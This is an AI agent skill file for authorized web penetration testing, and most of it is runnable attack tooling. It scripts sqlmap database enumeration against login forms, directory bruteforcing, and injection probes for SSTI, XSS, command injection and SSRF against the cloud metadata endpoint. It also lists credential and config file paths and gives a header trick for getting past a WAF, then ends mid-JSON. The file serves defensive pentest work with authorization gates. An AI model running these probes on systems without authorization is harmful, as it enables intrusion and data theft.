---
name: red-team-webrecon
description: >
  Deep web application reconnaissance and vulnerability assessment skill for authorized red team
  operations. Invoked automatically by red-team-recon when HTTP/HTTPS services are detected on
  any port. Also trigger directly when a user provides a URL or web target and asks for web recon,
  web vulnerability scan, app security assessment, directory bruteforce, authentication testing,
  login bypass check, or any web-specific security analysis. Covers full web recon pipeline:
  page crawl → asset discovery → auth detection → directory enumeration → vulnerability probing
  (SSTI, IDOR, XSS, CSRF, SQLi indicators, SSRF, Command Injection, SSL/TLS, Data Leakage,
  Directory Listing, Insecure APIs) → conditional sqlmap approval gate → consolidated report.
  ALWAYS use this skill for any task involving web application security testing, even if the
  user doesn't explicitly name a vulnerability class.
compatibility:
  tools:
    - bash
    - web_fetch (page crawling and probing)
    - web_search (CVE/config lookups)
  requirements:
    - curl >= 7.68
    - python3 (requests, beautifulsoup4, urllib3)
    - nmap (for ssl-enum-ciphers NSE)
    - sqlmap (optional — only invoked after explicit human approval)
    - wget (for SecList wordlist download)
    - Authorized written scope covering this target — inherited from red-team-recon gate
      or confirmed independently if skill is invoked directly
---

# Red Team Web Recon Skill

Comprehensive automated web application security assessment for authorized penetration testing.
This skill runs a full passive + active recon pipeline against a web target, detects authentication
mechanisms, enumerates hidden content, probes for a wide range of vulnerability classes, and
produces a structured findings report. SQLi exploitation via sqlmap is conditionally gated behind
a human approval prompt triggered only when a login form is detected.

---

## ⚠️ Authorization Gate

If this skill is invoked **directly** (not via red-team-recon), confirm authorization first:

```
"Do you confirm you have written authorization to perform web application testing against [TARGET]?
Unauthorized testing may be illegal. Type YES to proceed."
```

If invoked via red-team-recon, authorization is already confirmed — skip this prompt.

---

## Inputs Expected (from red-team-recon or user)

| Parameter   | Example                        | Description                          |
|-------------|-------------------------------|--------------------------------------|
| `TARGET`    | `192.168.1.10` / `example.com`| Host IP or domain                    |
| `PORT`      | `80`, `443`, `8080`           | Web port to test                     |
| `PROTOCOL`  | `http` / `https`              | Derived from service detection       |
| `PRODUCT`   | `Apache httpd`, `nginx`       | From nmap service fingerprint        |
| `VERSION`   | `2.4.29`, `1.18.0`            | From nmap service fingerprint        |
| `BASE_URL`  | `https://example.com:8443`    | Constructed base URL for all probes  |

Set these variables at the start of every run.

---

## Workflow Overview

```
INPUT: BASE_URL + context from red-team-recon
         │
         ▼
  [1] Page Crawl & Asset Discovery
         │
         ▼
  [2] Authentication Detection
         │
         ├─── No Auth ──────────────────────────┐
         │                                       │
         ├─── Auth Detected (Form/Basic/SSO) ─► [2.5] SQLi Approval Gate
         │                                       │     (human prompt)
         │                                       │     YES ──► Run sqlmap
         │                                       │     NO  ──► Skip, continue
         ▼                                       ▼
  [3] Directory & Path Enumeration ◄─────────────┘
    (SecList raft-medium-directories, runs in parallel)
         │
         ▼
  [4] Vulnerability Probing (all classes, parallel)
    ├── SSTI
    ├── IDOR
    ├── XSS (Reflected)
    ├── CSRF
    ├── Command Injection
    ├── SSRF
    ├── Directory Listing
    ├── Data Leakage
    ├── Insecure API Endpoints
    └── SSL/TLS Misconfig
         │
         ▼
  [5] Consolidated Report
```

---

## Step 1 — Page Crawl & Asset Discovery

### 1a. Fetch Root Page

```bash
curl -sk -A "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36" \
     -D /tmp/webrecon_headers.txt \
     -o /tmp/webrecon_root.html \
     --max-time 15 \
     "$BASE_URL/"
```

### 1b. Parse & Collect Assets

From `/tmp/webrecon_root.html`, extract:

```python
from bs4 import BeautifulSoup

soup = BeautifulSoup(open('/tmp/webrecon_root.html'), 'html.parser')

assets = {
  'scripts':    [s.get('src')  for s in soup.find_all('script') if s.get('src')],
  'stylesheets':[l.get('href') for l in soup.find_all('link', rel='stylesheet')],
  'forms':      [],
  'links':      [a.get('href') for a in soup.find_all('a', href=True)],
  'iframes':    [i.get('src')  for i in soup.find_all('iframe')],
  'comments':   [c for c in soup.find_all(string=lambda t: isinstance(t, Comment))],
  'meta':       {m.get('name','').lower(): m.get('content','') for m in soup.find_all('meta')},
}

for form in soup.find_all('form'):
    fields = []
    for inp in form.find_all(['input','textarea','select']):
        fields.append({
            'name':  inp.get('name',''),
            'type':  inp.get('type','text'),
            'value': inp.get('value',''),
        })
    assets['forms'].append({
        'action': form.get('action', '/'),
        'method': form.get('method', 'GET').upper(),
        'fields': fields,
    })
```

### 1c. Crawl Linked Pages (depth-2)

For each internal link found, fetch and parse — collect additional forms, scripts, and endpoints.
Limit to same-origin links only. Cap at 50 pages to avoid infinite crawl.

```bash
# Track visited URLs in /tmp/visited_urls.txt
# Save all discovered forms to /tmp/all_forms.json
# Save all discovered endpoints to /tmp/all_endpoints.txt
```

### 1d. Response Headers Analysis

Parse `/tmp/webrecon_headers.txt` and record:

| Header                        | Present? | Value |
|-------------------------------|----------|-------|
| `Server`                      | —        | —     |
| `X-Powered-By`                | —        | —     |
| `X-Frame-Options`             | —        | —     |
| `Content-Security-Policy`     | —        | —     |
| `Strict-Transport-Security`   | —        | —     |
| `X-Content-Type-Options`      | —        | —     |
| `Referrer-Policy`             | —        | —     |
| `Permissions-Policy`          | —        | —     |
| `Set-Cookie` (flags)          | —        | —     |

Flag any missing security headers as **Informational** findings.
Flag `Server` or `X-Powered-By` disclosure as **Low** severity (version fingerprinting).

---

## Step 2 — Authentication Detection

Analyze collected pages and headers for authentication mechanisms.

### Detection Rules

| Auth Type       | Detection Signal |
|-----------------|-----------------|
| **Form-Based**  | Form with `type=password` field present; action points to login/signin/auth endpoint |
| **HTTP Basic**  | Response header `WWW-Authenticate: Basic` on any endpoint |
| **HTTP Digest** | Response header `WWW-Authenticate: Digest` |
| **SSO / OAuth** | Redirect to external domain (okta, auth0, microsoft, google, ping); `state=` + `code=` params in URL |
| **JWT**         | `Authorization: Bearer` in requests; JWT token in cookies or localStorage references in JS |
| **NTLM**        | `WWW-Authenticate: NTLM` or `Negotiate` header |
| **API Key**     | `X-Api-Key`, `X-Auth-Token`, `api_key=` params in discovered endpoints |

```bash
# Check for Basic/Digest/NTLM
grep -i "WWW-Authenticate" /tmp/webrecon_headers.txt

# Check login form presence
python3 -c "
import json
forms = json.load(open('/tmp/all_forms.json'))
login_forms = [f for f in forms if any(field['type']=='password' for field in f['fields'])]
print(json.dumps(login_forms, indent=2))
" > /tmp/login_forms.json
```

Set `AUTH_TYPE` to one of: `form`, `basic`, `digest`, `sso`, `jwt`, `ntlm`, `api_key`, `none`
Set `LOGIN_FORMS` from `/tmp/login_forms.json`

---

## Step 2.5 — SQLi Approval Gate (Conditional)

**ONLY execute this block if:**
- `AUTH_TYPE` is `form` OR `basic` OR `digest`
- AND `LOGIN_FORMS` is non-empty OR Basic auth endpoint is identified

### Prompt the human operator:

```
🔐 LOGIN FORM / BASIC AUTH DETECTED on [BASE_URL]

Auth Type : [AUTH_TYPE]
Form URL  : [form action URL]
Fields    : [field names]

Would you like to run sqlmap to test for SQL injection and authentication bypass?
This will send automated injection payloads to the login endpoint.

Type YES to proceed with sqlmap, or NO to skip and continue recon.
```

### If YES — Run sqlmap

#### For Form-Based Auth:

```bash
# First, grab a valid session cookie/CSRF token from the login page
curl -sc /tmp/cookies.txt -o /tmp/login_page.html "$FORM_URL"
CSRF_TOKEN=$(grep -oP 'name="[_csrf|csrf_token|_token].*?value="\K[^"]+' /tmp/login_page.html | head -1)

# Run sqlmap against the login form
sqlmap \
  -u "$FORM_URL" \
  --method="$FORM_METHOD" \
  --data="$FORM_DATA" \
  --cookie="$(cat /tmp/cookies.txt | tail -1 | awk '{print $6"="$7}')" \
  --level=3 \
  --risk=2 \
  --batch \
  --forms \
  --dbs \
  --auth-type=FORM \
  --random-agent \
  --output-dir=/tmp/sqlmap_output \
  2>&1 | tee /tmp/sqlmap_run.log

# Check for successful injection
SQLI_RESULT=$(grep -i "is vulnerable\|parameter.*injectable\|retrieved\|bypassed" /tmp/sqlmap_run.log)
```

#### For HTTP Basic Auth:

```bash
sqlmap \
  -u "$BASE_URL" \
  --level=3 \
  --risk=2 \
  --batch \
  --auth-type=Basic \
  --auth-cred="admin:admin" \
  --random-agent \
  --output-dir=/tmp/sqlmap_output \
  2>&1 | tee /tmp/sqlmap_run.log
```

#### Parse sqlmap results:

```python
import re

log = open('/tmp/sqlmap_run.log').read()

sqli_findings = {
    'vulnerable':         bool(re.search(r'is vulnerable', log, re.I)),
    'injectable_params':  re.findall(r"Parameter '(.+?)' is vulnerable", log),
    'dbms_detected':      re.search(r'back-end DBMS: (.+)', log),
    'databases_found':    re.findall(r'\[\*\] (.+)', log),
    'auth_bypass':        bool(re.search(r'bypass|authenticated|logged in', log, re.I)),
    'full_log_path':      '/tmp/sqlmap_output/',
}
# Save to /tmp/sqli_results.json
```

### If NO — Skip sqlmap

Set `SQLI_RESULTS = { "skipped": true, "reason": "operator declined" }`

---

## Step 3 — Directory & Path Enumeration

Run in **parallel** with Step 2.5 / sqlmap (do not wait for auth testing to complete).

### 3a. Download SecList Wordlist

```bash
WORDLIST="/tmp/raft-medium-directories-lowercase.txt"

if [ ! -f "$WORDLIST" ]; then
  wget -q -O "$WORDLIST" \
    "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/raft-medium-directories-lowercase.txt"
fi

WORD_COUNT=$(wc -l < "$WORDLIST")
echo "Loaded $WORD_COUNT paths for enumeration"
```

### 3b. Directory Bruteforce

```bash
# Use curl-based parallel bruteforce (no gobuster dependency)
# Chunk wordlist and run parallel curl processes

python3 << 'EOF'
import subprocess, threading, queue, json, time

BASE_URL  = open('/tmp/base_url.txt').read().strip()
WORDLIST  = '/tmp/raft-medium-directories-lowercase.txt'
THREADS   = 20
TIMEOUT   = 8
FOUND     = []
LOCK      = threading.Lock()

def probe(word):
    url = f"{BASE_URL}/{word.strip()}"
    try:
        result = subprocess.run(
            ['curl', '-sk', '-o', '/dev/null', '-w', '%{http_code}|%{size_download}|%{url_effective}',
             '--max-time', str(TIMEOUT), '-A', 'Mozilla/5.0', url],
            capture_output=True, text=True, timeout=TIMEOUT+2
        )
        code, size, final_url = result.stdout.strip().split('|')
        code = int(code)
        if code in [200, 201, 204, 301, 302, 307, 401, 403]:
            with LOCK:
                FOUND.append({
                    'path':     f"/{word.strip()}",
                    'url':      final_url,
                    'status':   code,
                    'size':     int(size),
                    'notable':  code in [200, 201, 401, 403],
                })
    except Exception:
        pass

words = open(WORDLIST).readlines()
q = queue.Queue()
for w in words: q.put(w)

def worker():
    while not q.empty():
        try: probe(q.get_nowait())
        except queue.Empty: break

threads = [threading.Thread(target=worker) for _ in range(THREADS)]
for t in threads: t.start()
for t in threads: t.join()

FOUND.sort(key=lambda x: x['status'])
json.dump(FOUND, open('/tmp/dir_enum_results.json','w'), indent=2)
print(f"Found {len(FOUND)} interesting paths")
EOF
```

### 3c. Interesting Path Classification

| Status Code | Classification |
|-------------|---------------|
| 200         | ✅ Accessible — review content |
| 401         | 🔐 Auth Required — note for auth testing |
| 403         | ⚠️ Forbidden — server knows it exists |
| 301/302/307 | 🔀 Redirect — follow and classify |
| 204         | ✅ Exists, no content |

Flag these specific patterns as high-priority if found:

```
/admin, /administrator, /wp-admin, /phpmyadmin, /manager, /console,
/api, /api/v1, /api/v2, /graphql, /swagger, /swagger-ui, /openapi,
/actuator, /actuator/env, /actuator/heapdump, /metrics, /health,
/backup, /bak, /.git, /.env, /config, /conf, /settings,
/upload, /uploads, /files, /static, /assets,
/debug, /test, /dev, /staging,
/.htaccess, /web.config, /robots.txt, /sitemap.xml
```

---

## Step 4 — Vulnerability Probing

Run all checks below. Most can run concurrently. Each probe is a targeted HTTP request with
a specific payload or condition check — not a full exploit.

---

### 4.1 — Server-Side Template Injection (SSTI)

**Target:** URL parameters, form fields, search boxes, any user-reflected input.

```bash
# Safe SSTI detection probes (math expressions — no destructive payloads)
SSTI_PROBES=('{{7*7}}' '${7*7}' '<%= 7*7 %>' '#{7*7}' '*{7*7}' '{{7*"7"}}')

for PROBE in "${SSTI_PROBES[@]}"; do
  ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PROBE'))")
  RESPONSE=$(curl -sk --max-time 10 "$BASE_URL/?q=$ENCODED&search=$ENCODED")

  # Check if the expression was evaluated (output: 49 for 7*7)
  if echo "$RESPONSE" | grep -qE '\b49\b|7777777'; then
    echo "SSTI_DETECTED: $PROBE on parameter"
  fi
done
```

**Finding Trigger:** If any probe returns the evaluated result (49 or "7777777"), flag as
**🔴 Critical — SSTI Detected**. Record the payload and reflected URL.

---

### 4.2 — Insecure Direct Object Reference (IDOR)

**Target:** URLs with numeric or sequential IDs in path or parameters.

```python
import re, subprocess, json

# Find IDOR candidates from crawled URLs
urls = open('/tmp/all_endpoints.txt').readlines()
idor_candidates = []

for url in urls:
    url = url.strip()
    # Match patterns like /user/123, /order/456, ?id=789, /profile/abc123
    if re.search(r'(/|=)(\d{1,10}|[a-f0-9]{8,36})(/|$|\?|&)', url):
        idor_candidates.append(url)

# For each candidate, probe with adjacent IDs
for url in idor_candidates[:20]:  # Cap at 20 probes
    modified = re.sub(r'(\d+)', lambda m: str(int(m.group())+1), url, count=1)
    r1 = subprocess.run(['curl','-sk','-o','/dev/null','-w','%{http_code}',url],
                        capture_output=True, text=True).stdout
    r2 = subprocess.run(['curl','-sk','-o','/dev/null','-w','%{http_code}',modified],
                        capture_output=True, text=True).stdout
    if r1 == '200' and r2 == '200':
        # Both IDs return 200 — possible IDOR
        print(f"IDOR_CANDIDATE: {url} -> {modified}")
```

**Finding Trigger:** If adjacent IDs both return 200 with differing body sizes,
flag as **🟠 High — Potential IDOR** with both URLs for manual verification.

---

### 4.3 — Cross-Site Scripting (XSS — Reflected)

**Target:** URL parameters, search fields, form inputs, error messages.

```bash
# Safe XSS detection probe — unique marker, no actual script execution
XSS_MARKER="xsstest$(date +%s)"
XSS_PROBE="<script>alert('$XSS_MARKER')</script>"
XSS_ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"$XSS_PROBE\"))")

# Probe common parameters
for PARAM in q search query s term input name id; do
  RESPONSE=$(curl -sk --max-time 10 "$BASE_URL/?$PARAM=$XSS_ENCODED")
  if echo "$RESPONSE" | grep -q "$XSS_MARKER"; then
    echo "XSS_REFLECTED: parameter=$PARAM"
  fi
done

# Also probe form fields
python3 << 'EOF'
import json, subprocess, urllib.parse

forms  = json.load(open('/tmp/all_forms.json'))
marker = open('/tmp/xss_marker.txt').read().strip()
probe  = f"<script>alert('{marker}')</script>"

for form in forms:
    data = {}
    for field in form['fields']:
        data[field['name']] = probe if field['type'] not in ['hidden','submit','file'] else field['value']
    encoded = urllib.parse.urlencode(data)
    action  = form['action']
    method  = form['method']

    if method == 'POST':
        r = subprocess.run(['curl','-sk','--max-time','10','-d',encoded,action],
                           capture_output=True, text=True)
    else:
        r = subprocess.run(['curl','-sk','--max-time','10',f"{action}?{encoded}"],
                           capture_output=True, text=True)

    if marker in r.stdout:
        print(f"XSS_FORM_REFLECTED: {action} fields={list(data.keys())}")
EOF
```

**Finding Trigger:** If marker appears unescaped in response, flag as **🔴 Critical — Reflected XSS**.

---

### 4.4 — Cross-Site Request Forgery (CSRF)

**Target:** All forms that perform state-changing actions (POST/PUT/DELETE).

```python
import json

forms = json.load(open('/tmp/all_forms.json'))

csrf_issues = []
for form in forms:
    if form['method'] in ['POST','PUT','DELETE','PATCH']:
        field_names = [f['name'].lower() for f in form['fields']]
        has_csrf_token = any(
            tok in name for name in field_names
            for tok in ['csrf','token','_token','nonce','authenticity']
        )
        # Also check response headers for CSRF cookie
        has_samesite = False  # check from header parse in step 1d

        if not has_csrf_token:
            csrf_issues.append({
                'form_action': form['action'],
                'method':      form['method'],
                'fields':      field_names,
                'issue':       'No CSRF token found in form fields',
            })

json.dump(csrf_issues, open('/tmp/csrf_results.json','w'), indent=2)
```

**Finding Trigger:** State-changing form with no CSRF token → **🟠 High — CSRF Vulnerability**.

---

### 4.5 — Command Injection

**Target:** Parameters that appear to interact with system commands
(ping, traceroute, nslookup, file path, filename, shell-like inputs).

```bash
# Safe time-based detection probe
CMD_PROBE_CANDIDATES=$(grep -oP '[?&][a-z_]*(cmd|exec|command|ping|host|ip|file|path|dir|run|shell)[a-z_]*=' \
                       /tmp/all_endpoints.txt | sed 's/^[?&]//' | cut -d= -f1 | sort -u)

for PARAM in $CMD_PROBE_CANDIDATES; do
  # Use sleep-based blind detection (2s delay = likely injectable)
  START=$(date +%s%3N)
  curl -sk --max-time 15 "$BASE_URL/?$PARAM=127.0.0.1%26sleep%202" -o /dev/null
  END=$(date +%s%3N)
  ELAPSED=$(( END - START ))

  if [ "$ELAPSED" -gt 1800 ]; then
    echo "CMD_INJECTION_CANDIDATE: param=$PARAM elapsed=${ELAPSED}ms"
  fi
done
```

**Finding Trigger:** Response delay >1.8s on sleep probe → **🔴 Critical — Command Injection Indicator**.

---

### 4.6 — Server-Side Request Forgery (SSRF)

**Target:** Parameters that accept URLs or IPs (url=, redirect=, callback=, webhook=, fetch=, src=).

```bash
# Use a canary URL — record the param/endpoint that triggered it
# In a real engagement this would be a Burp Collaborator or interactsh URL
# Here we probe internal addresses and check for differential responses

SSRF_CANDIDATES=$(grep -oP '[?&][a-z_]*(url|uri|redirect|callback|webhook|fetch|src|dest|target|host|endpoint)[a-z_]*=' \
                  /tmp/all_endpoints.txt | sed 's/^[?&]//' | cut -d= -f1 | sort -u)

INTERNAL_PROBES=("http://127.0.0.1/" "http://169.254.169.254/latest/meta-data/" "http://localhost/")

for PARAM in $SSRF_CANDIDATES; do
  for PROBE_URL in "${INTERNAL_PROBES[@]}"; do
    ENCODED=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PROBE_URL'))")
    RESPONSE=$(curl -sk --max-time 10 -w "\n%{http_code}" "$BASE_URL/?$PARAM=$ENCODED")
    STATUS=$(echo "$RESPONSE" | tail -1)
    BODY=$(echo "$RESPONSE" | head -n -1)

    # AWS metadata or localhost content in response = SSRF
    if echo "$BODY" | grep -qiE "ami-id|instance-id|root:x:|<!DOCTYPE|<html"; then
      echo "SSRF_CONFIRMED: param=$PARAM probe=$PROBE_URL status=$STATUS"
    elif [ "$STATUS" = "200" ]; then
      echo "SSRF_CANDIDATE: param=$PARAM probe=$PROBE_URL (200 returned, verify manually)"
    fi
  done
done
```

**Finding Trigger:** Internal content in response → **🔴 Critical — SSRF Confirmed**.
200 on internal probe → **🟠 High — Potential SSRF**.

---

### 4.7 — Directory Listing

**Target:** Directories discovered in Step 3 that return 200.

```bash
python3 << 'EOF'
import json, subprocess

dirs = json.load(open('/tmp/dir_enum_results.json'))
accessible = [d for d in dirs if d['status'] == 200]

dir_listing_found = []
for d in accessible:
    r = subprocess.run(['curl','-sk','--max-time','10', d['url']],
                       capture_output=True, text=True)
    body = r.stdout.lower()
    if any(sig in body for sig in
           ['index of /', 'parent directory', '[dir]', 'last modified', 'directory listing']):
        dir_listing_found.append(d['url'])
        print(f"DIR_LISTING: {d['url']}")

json.dump(dir_listing_found, open('/tmp/dir_listing_results.json','w'))
EOF
```

**Finding Trigger:** Directory index page returned → **🟠 High — Directory Listing Enabled**.

---

### 4.8 — Data Leakage

Check for accidentally exposed sensitive files and information.

```bash
SENSITIVE_PATHS=(
  "/.env" "/.env.local" "/.env.production" "/.env.backup"
  "/.git/config" "/.git/HEAD" "/.gitignore"
  "/config.php" "/config.yml" "/config.yaml" "/config.json"
  "/wp-config.php" "/web.config" "/application.properties"
  "/database.yml" "/secrets.yml" "/credentials.json"
  "/.htpasswd" "/.htaccess"
  "/backup.zip" "/backup.tar.gz" "/dump.sql" "/db.sql"
  "/phpinfo.php" "/info.php" "/test.php"
  "/swagger.json" "/openapi.json" "/api-docs" "/api/swagger"
  "/actuator/env" "/actuator/heapdump" "/actuator/mappings"
  "/server-status" "/server-info"
  "/robots.txt" "/sitemap.xml" "/crossdomain.xml" "/clientaccesspolicy.xml"
)

DATA_LEAK_FOUND=()

for PATH in "${SENSITIVE_PATHS[@]}"; do
  STATUS=$(curl -sk -o /tmp/leak_probe.html -w "%{http_code}" --max-time 8 "$BASE_URL$PATH")
  if [[ "$STATUS" == "200" ]]; then
    SIZE=$(wc -c < /tmp/leak_probe.html)
    if [[ "$SIZE" -gt 10 ]]; then
      SNIPPET=$(head -c 200 /tmp/leak_probe.html | strings)
      echo "DATA_LEAK: $BASE_URL$PATH (${SIZE} bytes) | snippet: $SNIPPET"
    fi
  fi
done
```

**Finding Trigger:**
- `.env`, `.git`, `config`, `credentials` exposed → **🔴 Critical — Sensitive File Exposed**
- `phpinfo`, `server-status` → **🟠 High — Info Disclosure**
- `robots.txt`, `sitemap.xml` → **⚪ Informational** (but parse for hidden paths)

---

### 4.9 — Insecure API Endpoints

```bash
# Collect API-like endpoints from crawl
grep -iE '/api/|/v[0-9]/|/graphql|/rest/|/json|/xml|/rpc' \
     /tmp/all_endpoints.txt > /tmp/api_endpoints.txt

python3 << 'EOF'
import subprocess, json

apis = open('/tmp/api_endpoints.txt').readlines()
base = open('/tmp/base_url.txt').read().strip()
findings = []

for api in apis:
    api = api.strip()

    # Test unauthenticated access
    r = subprocess.run(['curl','-sk','-w','\n%{http_code}','--max-time','10', api],
                        capture_output=True, text=True)
    lines = r.stdout.strip().split('\n')
    status = lines[-1]
    body   = '\n'.join(lines[:-1])

    if status == '200':
        # Check if response looks like sensitive data
        sensitive_keywords = ['password','secret','token','api_key','private','ssn',
                               'credit_card','email','phone','address','salary']
        hits = [kw for kw in sensitive_keywords if kw in body.lower()]
        if hits:
            findings.append({'url': api, 'status': status,
                             'sensitive_fields': hits, 'severity': 'Critical'})
        else:
            findings.append({'url': api, 'status': status,
                             'sensitive_fields': [], 'severity': 'Medium'})

    # Test HTTP verbs (should reject unknown methods)
    for method in ['PUT','DELETE','PATCH','OPTIONS']:
        r2 = subprocess.run(['curl','-sk','-X', method,'-w','\n%{http_code}',
                              '--max-time','10', api], capture_output=True, text=True)
        verb_status = r2.stdout.strip().split('\n')[-1]
        if verb_status in ['200','201']:
            findings.append({'url': api, 'method': method, 'status': verb_status,
                             'issue': f'{method} method allowed', 'severity': 'High'})

json.dump(findings, open('/tmp/api_findings.json','w'), indent=2)
EOF
```

**Finding Trigger:**
- Unauthenticated API returning sensitive fields → **🔴 Critical**
- Unauthenticated API returning any data → **🟡 Medium**
- Dangerous HTTP methods accepted → **🟠 High**

---

### 4.10 — SSL/TLS Misconfiguration

```bash
# Run nmap ssl-enum-ciphers if PROTOCOL is https
if [ "$PROTOCOL" = "https" ]; then

  nmap --script ssl-enum-ciphers -p $PORT $TARGET \
       -oN /tmp/ssl_scan.txt 2>&1

  # Also check certificate details
  echo | openssl s_client -connect $TARGET:$PORT -servername $TARGET 2>/dev/null \
       | openssl x509 -noout -text > /tmp/ssl_cert.txt

  python3 << 'EOF'
import subprocess, re

ssl_output = open('/tmp/ssl_scan.txt').read()
cert_output = open('/tmp/ssl_cert.txt').read()

findings = []

# Weak protocol detection
if re.search(r'SSLv2|SSLv3|TLSv1\.0|TLSv1\.1', ssl_output):
    protos = re.findall(r'(SSLv[23]|TLSv1\.[01])', ssl_output)
    findings.append({'issue': f'Weak protocols: {set(protos)}', 'severity': 'High'})

# Weak cipher detection
weak_ciphers = re.findall(r'(RC4|DES|3DES|NULL|EXPORT|MD5|anon)', ssl_output)
if weak_ciphers:
    findings.append({'issue': f'Weak ciphers: {set(weak_ciphers)}', 'severity': 'High'})

# Self-signed / expired cert
if 'self-signed' in cert_output.lower() or 'unable to get local issuer' in cert_output:
    findings.append({'issue': 'Self-signed certificate', 'severity': 'Medium'})

# Certificate expiry check
expiry = re.search(r'Not After\s*:\s*(.+)', cert_output)
if expiry:
    findings.append({'issue': f'Cert expires: {expiry.group(1).strip()}', 'severity': 'Info'})

# HSTS check
hsts = open('/tmp/webrecon_headers.txt').read()
if 'Strict-Transport-Security' not in hsts:
    findings.append({'issue': 'HSTS header missing', 'severity': 'Medium'})

import json
json.dump(findings, open('/tmp/ssl_findings.json','w'), indent=2)
print('\n'.join(str(f) for f in findings))
EOF

fi
```

**Finding Triggers:**
- SSLv2/SSLv3/TLS1.0/1.1 → **🟠 High — Weak Protocol**
- RC4/DES/NULL/EXPORT ciphers → **🟠 High — Weak Cipher**
- Self-signed cert → **🟡 Medium**
- Missing HSTS → **🟡 Medium**

---

## Step 5 — Consolidated Report

Merge all findings from Steps 1–4 into the final report.

```markdown
# 🌐 Web Recon Report — [BASE_URL]
**Scan Date:** [DATE]
**Invoked By:** red-team-recon / direct
**Port:** [PORT] | **Protocol:** [PROTOCOL] | **Product:** [PRODUCT] [VERSION]

---

## 📋 Executive Summary

| Metric                    | Value |
|---------------------------|-------|
| Base URL                  | [BASE_URL] |
| Pages Crawled             | [N] |
| Assets Discovered         | [scripts: N, forms: N, links: N] |
| Auth Type Detected        | [AUTH_TYPE] |
| SQLi Tested               | [YES/NO/SKIPPED] |
| SQLi Vulnerable           | [YES/NO/N/A] |
| Directories Enumerated    | [N paths probed] |
| Hidden Paths Found        | [N] |
| 🔴 Critical Findings      | [N] |
| 🟠 High Findings          | [N] |
| 🟡 Medium Findings        | [N] |
| 🟢 Low / Info Findings    | [N] |

---

## 🔐 Authentication

| Property         | Value |
|-----------------|-------|
| Auth Type       | [form / basic / sso / none] |
| Login URL       | [URL] |
| Form Fields     | [field names] |
| SSO Provider    | [provider name or N/A] |
| SQLi Tested     | [yes/no] |
| Auth Bypass     | [✅ YES / ❌ NO / ⏭️ Skipped] |
| sqlmap DB Dump  | [databases found or N/A] |

---

## 📂 Hidden Paths Discovered

| Path | Status | Classification | Notes |
|------|--------|---------------|-------|
| /admin | 200 | ✅ Accessible | Admin panel — review immediately |
| /api/v1 | 200 | ✅ Accessible | API endpoint |
| /.env | 200 | 🔴 CRITICAL | Sensitive file exposed |
| /backup | 403 | ⚠️ Forbidden | Server aware, blocked |
| /manager | 401 | 🔐 Auth Required | Tomcat manager? |

---

## 🛡️ Vulnerability Findings

| # | Vulnerability | Severity | Location | Evidence | Recommendation |
|---|--------------|----------|----------|----------|---------------|
| 1 | SSTI | 🔴 Critical | `/?search={{7*7}}` | Response contains `49` | Sanitize all template inputs; use sandboxed engines |
| 2 | Reflected XSS | 🔴 Critical | `/?q=<script>` | Marker reflected unescaped | Encode output; implement CSP |
| 3 | CSRF | 🟠 High | `/profile/update` | No CSRF token in POST form | Add CSRF tokens to all state-changing forms |
| 4 | IDOR | 🟠 High | `/api/user/1` → `/api/user/2` | Both return 200 with user data | Enforce object-level authorization |
| 5 | SSRF | 🔴 Critical | `?url=http://169.254.169.254/` | AWS metadata returned | Whitelist allowed destinations; block internal ranges |
| 6 | Command Injection | 🔴 Critical | `?host=127.0.0.1%26sleep+2` | 2s delay detected | Sanitize inputs; avoid shell execution |
| 7 | Directory Listing | 🟠 High | `/uploads/` | Index page rendered | Disable directory indexes in server config |
| 8 | Data Leakage | 🔴 Critical | `/.env` | DB credentials exposed | Remove from web root; add to .gitignore |
| 9 | Insecure API | 🟠 High | `/api/v1/users` | Unauthenticated 200 | Require auth on all API endpoints |
| 10 | Weak TLS | 🟠 High | Port 443 | TLSv1.0, RC4 cipher | Disable TLS<1.2; remove weak ciphers |
| 11 | Missing Headers | 🟡 Medium | All responses | No CSP, no X-Frame-Options | Add security headers |
| 12 | SQLi | 🔴 Critical | `/login` (user field) | sqlmap confirmed injectable | Parameterized queries; WAF |

---

## 🗂️ Assets Discovered

### Scripts
| URL | Notes |
|-----|-------|
| [script src] | Check for hardcoded keys, endpoints |

### Forms
| Action | Method | Fields |
|--------|--------|--------|
| /login | POST | username, password, csrf_token |

### API Endpoints
| Endpoint | Method | Auth Required | Sensitive Data |
|----------|--------|---------------|---------------|
| /api/v1/users | GET | ❌ No | ✅ Yes |

---

## 📌 Recommendations (Priority Order)

1. 🔴 Remove `.env` and all config files from web root immediately.
2. 🔴 Patch SSTI — sanitize and escape all template inputs.
3. 🔴 Patch command injection — never pass user input to shell commands.
4. 🔴 Fix SSRF — whitelist outbound destinations; block RFC1918 ranges.
5. 🔴 Parameterize all SQL queries (SQLi confirmed via sqlmap).
6. 🟠 Add CSRF tokens to all state-changing forms.
7. 🟠 Enforce object-level authorization on `/api/user/{id}`.
8. 🟠 Disable directory listing on all directories.
9. 🟠 Upgrade TLS to 1.2+ only; disable RC4/DES ciphers.
10. 🟡 Add missing security response headers (CSP, HSTS, X-Frame-Options).

---

*Report generated by red-team-webrecon — authorized use only.*
*Parent engagement: red-team-recon @ [TARGET]*
```

---

## Error Handling

| Scenario | Action |
|----------|--------|
| SecList download fails | Use built-in fallback list of 200 common paths in `/tmp/fallback_dirs.txt` |
| Page returns no HTML | Try with different User-Agent; note WAF/bot protection in report |
| All probes return 403 | Likely WAF — note in report; try with `X-Forwarded-For: 127.0.0.1` header |
| curl timeout on all requests | Target may be rate-limiting — reduce thread count, add delay between requests |
| SSL cert errors | Use `-sk` flags (already set); note cert error as finding |
| sqlmap not installed | Skip SQLi; add note: "Install sqlmap for automated injection testing" |
| No forms found | Skip CSRF + SQLi sections; note in report |
| GraphQL endpoint found | Note for manual review — GraphQL introspection may expose full schema |

---

## Fallback Directory List (if SecList unavailable)

Save to `/tmp/fallback_dirs.txt` if wget fails:

```
admin, administrator, login, dashboard, api, api/v1, api/v2, graphql,
swagger, swagger-ui, docs, config, backup, test, dev, staging, debug,
upload, uploads, files, static, assets, images, js, css, fonts,
wp-admin, phpmyadmin, manager, console, portal, panel, control,
actuator, metrics, health, status, info, env, .env, .git,
robots.txt, sitemap.xml, server-status, phpinfo.php
```

---

## Integration Notes (for red-team-recon)

This skill returns results to red-team-recon via `/tmp/webrecon_[PORT]_report.json`:

```json
{
  "port":             443,
  "base_url":         "https://example.com:443",
  "auth_type":        "form",
